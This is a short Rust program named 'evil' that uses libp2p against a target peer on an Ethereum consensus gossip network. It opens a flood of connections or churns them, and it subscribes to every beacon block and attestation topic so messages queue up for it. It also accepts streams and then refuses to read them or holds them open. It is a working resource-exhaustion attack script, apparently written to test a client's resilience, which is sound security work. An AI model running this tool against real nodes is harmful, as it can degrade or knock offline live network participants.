//! evil <addr> <id> <mode> <n> <period_ms> <secs>
use std::time::Duration; use futures::{AsyncWriteExt,StreamExt}; use libp2p::{*,swarm::{SwarmEvent,dial_opts::{DialOpts,PeerCondition}}}; use tokio::time::*;
const M:StreamProtocol=StreamProtocol::new("/meshsub/1.2.0"); const W:StreamProtocol=StreamProtocol::new("/waggle/1.0"); const G:StreamProtocol=StreamProtocol::new("/ipfs/ping/1.0.0");
#[tokio::main] async fn main(){ let a:Vec<String>=std::env::args().collect(); let ad:Multiaddr=a[1].parse().unwrap(); let id:PeerId=a[2].parse().unwrap(); let mode=a[3].clone(); let n:usize=a[4].parse().unwrap(); let per:u64=a[5].parse().unwrap(); let secs:u64=a[6].parse().unwrap();
 let mut s=SwarmBuilder::with_new_identity().with_tokio().with_tcp(tcp::Config::default(),noise::Config::new,yamux::Config::default).unwrap().with_quic().with_behaviour(|_|libp2p_stream::Behaviour::new()).unwrap().with_swarm_config(|c|c.with_idle_connection_timeout(Duration::from_secs(3600))).build();
 let mut c=s.behaviour().new_control(); let mut mi=c.accept(M).unwrap(); let mut wi=c.accept(W).unwrap(); let mut gi=c.accept(G).unwrap();
 let cnt=std::sync::Arc::new([const{std::sync::atomic::AtomicUsize::new(0)};4]); use std::sync::atomic::Ordering::Relaxed;
 let (k,refuse)=(cnt.clone(),mode.contains("refuse")); tokio::spawn(async move{let mut h=vec![];while let Some(x)=mi.next().await{k[0].fetch_add(1,Relaxed);if !refuse{h.push(x)}}});
 let k=cnt.clone(); tokio::spawn(async move{while let Some(x)=wi.next().await{k[1].fetch_add(1,Relaxed);drop(x)}});
 let k=cnt.clone(); tokio::spawn(async move{while let Some(x)=gi.next().await{k[2].fetch_add(1,Relaxed);tokio::spawn(async move{sleep(Duration::from_secs(1)).await;drop(x)});}});
 let dial=|s:&mut Swarm<libp2p_stream::Behaviour>|{let _=s.dial(DialOpts::peer_id(id).condition(PeerCondition::Always).addresses(vec![ad.clone()]).build());};
 dial(&mut s); let mut conns:std::collections::VecDeque<swarm::ConnectionId>=Default::default(); let mut total=0; let end=Instant::now()+Duration::from_secs(secs); let mut t=interval(Duration::from_millis(per)); let mut subbed=false;
 loop{tokio::select!{ _=sleep_until(end)=>break, _=t.tick(), if !conns.is_empty()=>{ if mode.starts_with("churn"){ if conns.len()>1{let x=conns.pop_back().unwrap(); s.close_connection(x);} dial(&mut s);} else if mode.starts_with("many")&&total<n{dial(&mut s);} },
  e=s.select_next_some()=>match e{SwarmEvent::ConnectionEstablished{connection_id,..}=>{conns.push_back(connection_id);total+=1; if !subbed{subbed=true;let mut c=c.clone();tokio::spawn(async move{ // subscribe to all topics so that published messages are queued for us
     let mut rpc=vec![]; let mut names:Vec<String>=vec!["beacon_block".into()]; names.extend((0..64).map(|i|format!("beacon_attestation_{i}"))); for t in names{let t=format!("/eth2/07070707/{t}/ssz_snappy"); let l=t.len() as u8; rpc.extend([0x0a,l+4,0x08,1,0x12,l]);rpc.extend(t.as_bytes());}
     let mut f=vec![(rpc.len()&127) as u8|128,(rpc.len()>>7) as u8]; f.extend(rpc); let mut st=c.open_stream(id,M).await.unwrap(); st.write_all(&f).await.unwrap(); st.flush().await.unwrap(); std::future::pending::<()>().await;});}}
   SwarmEvent::ConnectionClosed{connection_id,..}=>conns.retain(|x|*x!=connection_id),_=>{}}}}
 println!("connections opened {total} still {} | meshsub streams {} waggle {} ping {}",conns.len(),cnt[0].load(Relaxed),cnt[1].load(Relaxed),cnt[2].load(Relaxed)); }
